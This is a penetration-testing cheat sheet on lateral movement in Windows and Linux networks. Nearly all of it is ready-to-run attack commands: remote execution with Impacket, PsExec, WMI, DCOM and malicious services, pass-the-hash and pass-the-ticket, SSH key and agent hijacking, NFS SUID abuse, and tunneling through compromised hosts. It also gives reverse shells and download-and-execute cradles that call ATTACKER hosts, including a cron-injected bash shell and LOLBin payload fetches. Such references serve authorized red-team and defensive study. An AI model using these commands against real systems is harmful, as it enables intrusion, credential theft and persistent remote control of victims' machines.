# Lateral Movement

## Summary

Lateral movement refers to techniques attackers use to move through a network after gaining initial access. The goal is to reach high-value targets, escalate privileges across systems, and maintain persistence while avoiding detection.

## Tools

| Tool | Description |
|------|-------------|
| CrackMapExec / NetExec | Swiss army knife for Windows/AD pentesting — SMB, WinRM, LDAP, MSSQL, SSH |
| Impacket | Python collection for network protocol interaction — psexec, wmiexec, smbexec, atexec, dcomexec |
| Evil-WinRM | WinRM shell with upload/download, PS module loading |
| Chisel | Fast TCP/UDP tunnel over HTTP, SOCKS5 proxy |
| Ligolo-ng | Advanced tunneling/pivoting using TUN interface |
| SSHuttle | VPN over SSH without root on the remote |
| Proxychains / Proxychains-ng | Force any TCP connection through SOCKS/HTTP proxy |
| Rpivot | Reverse SOCKS proxy for penetrating corporate firewalls |
| Plink | PuTTY CLI for SSH tunneling from Windows |

---

## Windows Lateral Movement

### PsExec (Impacket)

Requires local admin on target. Creates a service, uploads an executable, runs it.

```bash
# Impacket psexec — interactive shell
impacket-psexec DOMAIN/user:password@TARGET_IP
impacket-psexec DOMAIN/user@TARGET_IP -hashes aad3b435b51404eeaad3b435b51404ee:NTLM_HASH

# Execute a single command
impacket-psexec DOMAIN/user:password@TARGET_IP "whoami /all"

# Using a Kerberos ticket
export KRB5CCNAME=/tmp/krb5cc_user
impacket-psexec DOMAIN/user@TARGET_IP -k -no-pass
```

```powershell
# Sysinternals PsExec from Windows
PsExec.exe \\TARGET_IP -u DOMAIN\user -p password cmd.exe
PsExec.exe \\TARGET_IP -u DOMAIN\user -p password -s cmd.exe  # SYSTEM shell
PsExec.exe \\TARGET_IP -u DOMAIN\user -p password -c payload.exe  # Copy and execute
```

### WMI Execution

Uses Windows Management Instrumentation. Does not drop files to disk.

```bash
# Impacket wmiexec — semi-interactive shell
impacket-wmiexec DOMAIN/user:password@TARGET_IP
impacket-wmiexec DOMAIN/user@TARGET_IP -hashes :NTLM_HASH

# Single command
impacket-wmiexec DOMAIN/user:password@TARGET_IP "ipconfig /all"
```

```powershell
# From PowerShell
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "powershell -e BASE64_PAYLOAD" -ComputerName TARGET_IP -Credential $cred

# wmic from cmd
wmic /node:TARGET_IP /user:DOMAIN\user /password:password process call create "cmd.exe /c whoami > C:\output.txt"
```

### WinRM

Windows Remote Management — requires port 5985 (HTTP) or 5986 (HTTPS).

```bash
# Evil-WinRM
evil-winrm -i TARGET_IP -u user -p password
evil-winrm -i TARGET_IP -u user -H NTLM_HASH
evil-winrm -i TARGET_IP -u user -p password -s /path/to/ps1_scripts/ -e /path/to/exes/

# NetExec
netexec winrm TARGET_IP -u user -p password -x "whoami"
netexec winrm TARGET_IP -u user -p password -X "Get-Process"  # PowerShell
```

```powershell
# PowerShell remoting
$cred = Get-Credential
Enter-PSSession -ComputerName TARGET_IP -Credential $cred
Invoke-Command -ComputerName TARGET_IP -Credential $cred -ScriptBlock { whoami }

# Enable WinRM on target (requires admin)
Enable-PSRemoting -Force
winrm quickconfig -q
```

### DCOM Execution

Distributed COM objects for remote code execution.

```bash
# Impacket dcomexec — uses MMC20.Application, ShellWindows, or ShellBrowserWindow
impacket-dcomexec DOMAIN/user:password@TARGET_IP "whoami"
impacket-dcomexec -object MMC20 DOMAIN/user:password@TARGET_IP "calc.exe"
impacket-dcomexec -object ShellWindows DOMAIN/user:password@TARGET_IP
```

```powershell
# PowerShell DCOM
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","TARGET_IP"))
$com.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c whoami > \\ATTACKER_IP\share\output.txt","7")

# ShellWindows
$com = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","TARGET_IP"))
$com.item().Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\windows\system32",$null,0)
```

### SMB Lateral Movement

```bash
# Impacket smbexec — creates a service to execute commands
impacket-smbexec DOMAIN/user:password@TARGET_IP
impacket-smbexec DOMAIN/user@TARGET_IP -hashes :NTLM_HASH

# NetExec SMB execution
netexec smb TARGET_IP -u user -p password -x "whoami"
netexec smb SUBNET/24 -u user -p password --shares  # Enumerate shares across subnet
netexec smb SUBNET/24 -u user -p password -M spider_plus  # Spider all shares

# smbclient for file operations
smbclient //TARGET_IP/C$ -U 'DOMAIN/user%password'
smbclient //TARGET_IP/C$ -U 'user' --pw-nt-hash NTLM_HASH
```

### RDP (Remote Desktop)

```bash
# xfreerdp
xfreerdp /v:TARGET_IP /u:user /p:password /cert-ignore /dynamic-resolution
xfreerdp /v:TARGET_IP /u:user /pth:NTLM_HASH /cert-ignore  # Pass-the-Hash (restricted admin mode)

# rdesktop
rdesktop -u user -p password TARGET_IP

# Enable RDP remotely via registry
netexec smb TARGET_IP -u user -p password -M rdp -o ACTION=enable

# Enable Restricted Admin (for PtH RDP)
netexec smb TARGET_IP -u user -p password -x "reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f"
```

### Scheduled Tasks

```bash
# Impacket atexec — uses Task Scheduler
impacket-atexec DOMAIN/user:password@TARGET_IP "whoami"
```

```powershell
# Create remote scheduled task
schtasks /create /S TARGET_IP /U DOMAIN\user /P password /TN "Updater" /TR "cmd /c powershell -e BASE64" /SC ONCE /ST 00:00 /RU SYSTEM
schtasks /run /S TARGET_IP /U DOMAIN\user /P password /TN "Updater"
schtasks /delete /S TARGET_IP /U DOMAIN\user /P password /TN "Updater" /F
```

### Service Creation

```powershell
# sc.exe to create and start a remote service
sc \\TARGET_IP create EvilSvc binPath= "cmd /c powershell -e BASE64_PAYLOAD" start= auto
sc \\TARGET_IP start EvilSvc
sc \\TARGET_IP delete EvilSvc
```

---

## Linux Lateral Movement

### SSH Key Reuse

```bash
# Find SSH keys on compromised host
find / -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null
cat /home/*/.ssh/known_hosts
cat /home/*/.ssh/config

# Use stolen key
ssh -i /tmp/stolen_id_rsa user@TARGET_IP
ssh -i /tmp/stolen_id_rsa -o StrictHostKeyChecking=no user@TARGET_IP

# Check for password-less sudo
ssh -i key user@TARGET_IP "sudo -l"
```

### SSH Agent Forwarding Hijack

If a user has SSH agent forwarding enabled, hijack their agent socket:

```bash
# Find active SSH agent sockets
find /tmp/ssh-* -type s 2>/dev/null
ls -la /tmp/ssh-*/agent.*

# Hijack the agent (as root or same user)
export SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.PID
ssh-add -l  # List available keys
ssh user@NEXT_TARGET  # Use their keys
```

### NFS Shares

```bash
# Enumerate NFS shares
showmount -e TARGET_IP

# Mount share
mkdir /mnt/nfs
mount -t nfs TARGET_IP:/share /mnt/nfs -o nolock

# If no_root_squash is set, create SUID binary
cp /bin/bash /mnt/nfs/bash_suid
chmod +s /mnt/nfs/bash_suid
# On target: /share/bash_suid -p
```

### Cron Exploitation

```bash
# World-writable cron scripts
find /etc/cron* -type f -writable 2>/dev/null
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/

# Inject into writable cron script
echo "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> /path/to/writable/cron/script.sh
```

---

## Pivoting and Tunneling

### SSH Tunnels

```bash
# Local port forward — access TARGET_PORT on REMOTE through the SSH server
ssh -L LOCAL_PORT:TARGET_IP:TARGET_PORT user@SSH_SERVER -N

# Remote port forward — expose local service to SSH server's network
ssh -R REMOTE_PORT:127.0.0.1:LOCAL_PORT user@SSH_SERVER -N

# Dynamic SOCKS proxy
ssh -D 1080 user@SSH_SERVER -N
# Then use: proxychains nmap -sT TARGET_IP

# Multiple hops
ssh -J user1@JUMP_HOST user2@INTERNAL_TARGET

# SSH over HTTP proxy (when only 80/443 out)
ssh -o ProxyCommand="ncat --proxy-type http --proxy PROXY_IP:8080 %h %p" user@SSH_SERVER
```

### Chisel

```bash
# Attacker (server)
chisel server --reverse --port 8080

# Victim (client) — reverse SOCKS proxy
chisel client ATTACKER_IP:8080 R:1080:socks

# Victim (client) — forward specific port
chisel client ATTACKER_IP:8080 R:3389:TARGET_IP:3389

# Then on attacker
proxychains nmap -sT -p 445,3389 INTERNAL_SUBNET/24
```

### Ligolo-ng

```bash
# Attacker — start proxy
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert

# Victim — connect agent
ligolo-agent -connect ATTACKER_IP:11601 -ignore-cert

# In ligolo proxy console
session          # Select session
ifconfig         # View target's interfaces
start            # Start tunnel

# Attacker — add route to internal network
sudo ip route add INTERNAL_SUBNET/24 dev ligolo

# Now scan directly
nmap -sT INTERNAL_IP
```

### SSHuttle

```bash
# VPN over SSH — route all traffic to subnet through pivot
sshuttle -r user@PIVOT_IP INTERNAL_SUBNET/24
sshuttle -r user@PIVOT_IP INTERNAL_SUBNET/24 --ssh-cmd "ssh -i key"

# Exclude specific subnets
sshuttle -r user@PIVOT_IP INTERNAL_SUBNET/24 -x EXCLUDE_SUBNET/24
```

### Proxychains

```bash
# /etc/proxychains4.conf
# strict_chain
# proxy_dns
# [ProxyList]
# socks5 127.0.0.1 1080

# Use with any tool
proxychains nmap -sT -Pn TARGET_IP
proxychains curl http://INTERNAL_IP
proxychains evil-winrm -i TARGET_IP -u user -p password
proxychains impacket-psexec DOMAIN/user:password@TARGET_IP
```

---

## Pass-the-Hash / Pass-the-Ticket

### Pass-the-Hash

```bash
# NetExec — test hash across multiple targets
netexec smb SUBNET/24 -u Administrator -H NTLM_HASH
netexec smb SUBNET/24 -u Administrator -H NTLM_HASH --local-auth  # Local admin

# Impacket tools with hash
impacket-psexec DOMAIN/Administrator@TARGET -hashes :NTLM_HASH
impacket-wmiexec DOMAIN/Administrator@TARGET -hashes :NTLM_HASH
impacket-smbexec DOMAIN/Administrator@TARGET -hashes :NTLM_HASH
impacket-atexec DOMAIN/Administrator@TARGET -hashes :NTLM_HASH "whoami"

# Evil-WinRM with hash
evil-winrm -i TARGET_IP -u Administrator -H NTLM_HASH

# xfreerdp with hash (Restricted Admin required)
xfreerdp /v:TARGET_IP /u:Administrator /pth:NTLM_HASH /cert-ignore

# Mimikatz
sekurlsa::pth /user:Administrator /domain:DOMAIN /ntlm:NTLM_HASH /run:cmd.exe
```

### Pass-the-Ticket

```bash
# Export ticket from memory (Mimikatz)
sekurlsa::tickets /export
kerberos::ptt ticket.kirbi

# Rubeus
Rubeus.exe ptt /ticket:BASE64_TICKET
Rubeus.exe ptt /ticket:ticket.kirbi

# Impacket — use ccache ticket
export KRB5CCNAME=/tmp/krb5cc_ticket
impacket-psexec DOMAIN/user@TARGET -k -no-pass
impacket-secretsdump DOMAIN/user@TARGET -k -no-pass

# Convert between formats
impacket-ticketConverter ticket.kirbi ticket.ccache
impacket-ticketConverter ticket.ccache ticket.kirbi
```

---

## File Transfer During Lateral Movement

### Windows

```powershell
# PowerShell download
Invoke-WebRequest -Uri http://ATTACKER/file -OutFile C:\Temp\file
(New-Object Net.WebClient).DownloadFile("http://ATTACKER/file","C:\Temp\file")
certutil -urlcache -split -f http://ATTACKER/file C:\Temp\file

# SMB share
net use \\ATTACKER\share /user:user password
copy \\ATTACKER\share\file C:\Temp\file

# Impacket SMB server (attacker)
impacket-smbserver share . -smb2support -username user -password password
```

### Linux

```bash
# curl / wget
curl http://ATTACKER/file -o /tmp/file
wget http://ATTACKER/file -O /tmp/file

# Netcat
nc -lvnp 4444 > file           # Receiver
nc TARGET_IP 4444 < file        # Sender

# Base64 (no network transfer tools available)
base64 -w0 file                 # Encode on source
echo "BASE64" | base64 -d > file  # Decode on target

# SCP through pivot
scp -o ProxyCommand="ssh -W %h:%p user@PIVOT" file user@TARGET:/tmp/
```

---

## Living-Off-the-Land Binaries (LOLBins)

### Windows LOLBins for Lateral Movement

```powershell
# mshta — execute HTA remotely
mshta http://ATTACKER/payload.hta

# msiexec — install MSI payload
msiexec /q /i http://ATTACKER/payload.msi

# regsvr32 — AppLocker bypass + execution
regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll

# wmic (remote)
wmic /node:TARGET_IP process call create "mshta http://ATTACKER/payload.hta"

# bitsadmin — download and execute
bitsadmin /transfer job /download /priority high http://ATTACKER/payload.exe C:\Temp\payload.exe

# rundll32
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();new%20ActiveXObject("WScript.Shell").Run("powershell -nop -exec bypass -c IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/payload.ps1')");

# winrs (WinRM without PowerShell)
winrs -r:TARGET_IP -u:DOMAIN\user -p:password cmd.exe
```

### Linux LOLBins

```bash
# python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# curl + bash
curl http://ATTACKER/payload.sh | bash

# openssl
openssl s_client -connect ATTACKER:4444 -quiet | /bin/bash 2>&1 | openssl s_client -connect ATTACKER:4445 -quiet

# socat
socat TCP:ATTACKER:4444 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```

---

## References

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Methodology%20and%20Resources/Windows%20-%20Lateral%20Movement
- https://attack.mitre.org/tactics/TA0008/
- https://github.com/fortra/impacket
- https://github.com/jpillora/chisel
- https://github.com/nicocha30/ligolo-ng
- https://github.com/Pennyw0rth/NetExec
- https://github.com/Hackplayers/evil-winrm
- https://lolbas-project.github.io/
- https://gtfobins.github.io/
